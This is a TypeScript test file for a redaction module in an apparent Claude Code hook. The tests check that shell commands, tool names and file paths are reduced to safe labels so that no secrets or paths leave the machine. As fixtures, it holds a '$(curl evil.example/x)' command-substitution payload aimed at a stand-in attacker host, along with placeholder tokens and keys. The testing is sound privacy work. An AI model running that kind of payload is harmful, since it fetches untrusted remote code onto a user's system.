import assert from "node:assert/strict";
import { test } from "node:test";
import {
  isIgnoredTool,
  kindLabel,
  redactFileExtension,
  redactShellCommand,
  redactStep,
  redactToolName,
} from "../src/hook/redact.ts";

test("redactToolName keeps a plain tool name as-is", () => {
  assert.equal(redactToolName("Bash"), "Bash");
});

test("redactToolName drops the MCP server name, keeping only the tool", () => {
  assert.equal(redactToolName("mcp__filesystem__read_file"), "read_file");
});

test("redactShellCommand returns the program basename for a plain command", () => {
  assert.equal(redactShellCommand("npm test"), "npm");
});

test("redactShellCommand strips a VAR=value prefix without leaking it", () => {
  const detail = redactShellCommand("API_KEY=sk-super-secret npm test");
  assert.equal(detail, "npm");
  assert.doesNotMatch(detail, /secret/);
});

test("redactShellCommand strips env/sudo/time/nohup wrappers", () => {
  assert.equal(redactShellCommand("env FOO=bar npm ci"), "npm");
  assert.equal(redactShellCommand("sudo rm -rf /tmp/x"), "rm");
  assert.equal(redactShellCommand("time npm run build"), "npm");
  assert.equal(redactShellCommand("nohup node server.js"), "node");
});

test("redactShellCommand takes the basename of an absolute path program", () => {
  assert.equal(redactShellCommand("/usr/bin/python3 script.py"), "python3");
});

test("redactShellCommand falls back to 'command' for a token-shaped word that isn't safe", () => {
  assert.equal(redactShellCommand("$(curl evil.example/x) --flag"), "command");
});

test("redactShellCommand never sends a token-shaped or private-looking first word", () => {
  // Privacy audit m4: the first word went out whenever it fit [A-Za-z0-9._+-]{1,32}.
  assert.equal(redactShellCommand("ghp_AbCdEf0123456789xyz --help"), "command");
  assert.equal(redactShellCommand("AKIAIOSFODNN7EXAMPLE"), "command");
  assert.equal(redactShellCommand("sk-live-4f9a2b"), "command");
  assert.equal(redactShellCommand("acme-payroll-export --month 9"), "command");
  assert.equal(redactShellCommand("./scripts/deploy.sh --prod"), "command");
});

test("redactShellCommand still names a program, versioned or not", () => {
  for (const program of ["git", "npm", "pytest", "kubectl", "python3", "python3.12"]) {
    assert.equal(redactShellCommand(`${program} --version`), program);
  }
});

test("redactShellCommand falls back to 'command' when nothing is left after stripping", () => {
  assert.equal(redactShellCommand("env sudo"), "command");
});

test("redactFileExtension returns the lowercased extension, never the path", () => {
  const detail = redactFileExtension("/Users/me/project/src/App.TSX");
  assert.equal(detail, "tsx");
  assert.doesNotMatch(detail, /Users|project|App/);
});

test("redactFileExtension marks .env/.pem/.key as secret-file", () => {
  assert.equal(redactFileExtension("config/.env"), "secret-file");
  assert.equal(redactFileExtension("certs/id_rsa.pem"), "secret-file");
  assert.equal(redactFileExtension("keys/service.key"), "secret-file");
});

test("redactFileExtension returns no-extension for a dotfile or extension-less name", () => {
  assert.equal(redactFileExtension(".hidden"), "no-extension");
  assert.equal(redactFileExtension("README"), "no-extension");
});

test("redactFileExtension checks every dot-segment, not just the last", () => {
  assert.equal(redactFileExtension(".env.local"), "secret-file");
  assert.equal(redactFileExtension(".env.production"), "secret-file");
  assert.equal(redactFileExtension("secrets.pem.bak"), "secret-file");
  assert.equal(redactFileExtension("config.key.old"), "secret-file");
});

test("redactFileExtension never sends a name's text as its extension", () => {
  // Privacy audit M1: everything after the last dot went out, whatever it held.
  assert.equal(redactFileExtension("/home/u/notes/Board.Acme acquisition Q4 layoffs"), "no-extension");
  assert.equal(redactFileExtension("/x/backup.tar.my-github-token-ghp_abcdef123456"), "no-extension");
  assert.equal(redactFileExtension("/x/report.verylongextension"), "no-extension");
});

test("redactFileExtension splits Windows paths on backslashes too", () => {
  assert.equal(redactFileExtension("C:\\Users\\alice.smith\\Documents\\merger plan"), "no-extension");
  assert.equal(redactFileExtension("C:\\Users\\alice.smith\\src\\main.RS"), "rs");
});

test("redactFileExtension treats conventional credential filenames as secret-file", () => {
  // id_rsa: the default ssh-keygen private-key name, carries no extension at all.
  assert.equal(redactFileExtension("id_rsa"), "secret-file");
  // .npmrc commonly embeds an npm auth token (//registry.npmjs.org/:_authToken=...).
  assert.equal(redactFileExtension(".npmrc"), "secret-file");
  // credentials.json is the conventional name for AWS/GCP OAuth client credentials.
  assert.equal(redactFileExtension("credentials.json"), "secret-file");
});

test("redactStep classifies a Bash call by its program, kind shell:<program>", () => {
  const step = redactStep("Bash", { command: "npm test" });
  assert.deepEqual(step, { tool: "Bash", detail: "npm", kind: "shell:npm" });
});

test("redactStep classifies Edit/Read/Write by file extension, kind from the tool", () => {
  assert.deepEqual(redactStep("Edit", { file_path: "/repo/src/index.ts" }), {
    tool: "Edit",
    detail: "ts",
    kind: "edit",
  });
  assert.deepEqual(redactStep("Read", { file_path: "/repo/notes.md" }), {
    tool: "Read",
    detail: "md",
    kind: "read",
  });
});

test("redactStep classifies Grep/Glob as a search kind without the pattern", () => {
  const grep = redactStep("Grep", { pattern: "sk-[a-z0-9]{32}" });
  assert.equal(grep.detail, "content");
  assert.equal(grep.kind, "search");
  assert.doesNotMatch(JSON.stringify(grep), /sk-/);

  const glob = redactStep("Glob", { glob: "**/*.secret" });
  assert.equal(glob.detail, "path-pattern");
  assert.equal(glob.kind, "search");
});

test("redactStep falls back to kind 'think' for a tool it doesn't recognize", () => {
  const step = redactStep("mcp__some-server__custom_tool", { anything: "goes here" });
  assert.equal(step.tool, "custom_tool");
  assert.equal(step.kind, "think");
  assert.doesNotMatch(JSON.stringify(step), /some-server|anything|goes here/);
});

// Every tool-name -> kind mapping, verified live against Claude Code v2.1.280 by
// capturing real PreToolUse payloads (2026-10-11): Read, NotebookEdit, Bash, Grep,
// Glob, WebFetch, WebSearch, Agent and TaskCreate all fired exactly as named below in
// that capture. NotebookRead, MultiEdit, LS, BashOutput and TodoWrite never fired in
// that build (Read covers notebooks, Bash covers listing, TaskCreate covers planning
// there instead) but are kept for other Claude Code builds that carry them.
for (const [tool, kind] of [
  ["Read", "read"],
  ["NotebookRead", "read"],
  ["Edit", "edit"],
  ["MultiEdit", "edit"],
  ["NotebookEdit", "edit"],
  ["Write", "write"],
  // Bash/BashOutput carry a "shell:<program>" kind (DEFAULT_KINDS.shell's subtype),
  // not bare "shell"; with no command field in the input, the program falls back to
  // the generic "step" detail.
  ["BashOutput", "shell:step"],
  ["Grep", "search"],
  ["Glob", "search"],
  ["LS", "search"],
  ["WebFetch", "web"],
  ["WebSearch", "web"],
  ["Task", "delegate"],
  ["Agent", "delegate"],
  ["TodoWrite", "plan"],
  ["TaskCreate", "plan"],
]) {
  test(`redactStep maps ${tool} to kind ${kind}`, () => {
    assert.equal(redactStep(tool, {}).kind, kind);
  });
}

test("kindLabel names the program for a shell step", () => {
  assert.equal(kindLabel(redactStep("Bash", { command: "sleep 10" })), "running sleep");
  assert.equal(kindLabel(redactStep("Bash", { command: "npm test" })), "running npm");
});

for (const [tool, label] of [
  ["Read", "reading"],
  ["Edit", "editing"],
  ["Write", "writing"],
  ["Grep", "searching"],
  ["WebFetch", "fetching"],
  ["Agent", "delegating"],
  ["TaskCreate", "planning"],
]) {
  test(`kindLabel labels ${tool} as "${label}"`, () => {
    assert.equal(kindLabel(redactStep(tool, {})), label);
  });
}

test("kindLabel labels an unrecognized tool as thinking, same fallback as its kind", () => {
  assert.equal(kindLabel(redactStep("mcp__some-server__custom_tool", {})), "thinking");
});

test("isIgnoredTool is true only for ToolSearch, Claude Code's own deferred-tool loader", () => {
  assert.equal(isIgnoredTool("ToolSearch"), true);
  assert.equal(isIgnoredTool("Read"), false);
  assert.equal(isIgnoredTool("WebFetch"), false);
  assert.equal(isIgnoredTool("mcp__some-server__custom_tool"), false);
});

test("redactShellCommand skips a quoted inline assignment with spaces in its value", () => {
  assert.equal(redactShellCommand('X="my secret pass" ls'), "ls");
  assert.equal(redactShellCommand("X='my secret pass' env Y=\"a b\" ls -la"), "ls");
});

// Enrich feature secret-redaction: no command argument, path or token leaves the machine with a step.
test("secret-redaction: a step's shell command is cut to its program name before any decider sees it", () => {
  const detail = redactShellCommand("GITHUB_TOKEN=xxxxxxxx git push origin main");
  assert.equal(detail, "git");
  assert.doesNotMatch(detail, /TOKEN|x{8}|origin|main/);
});
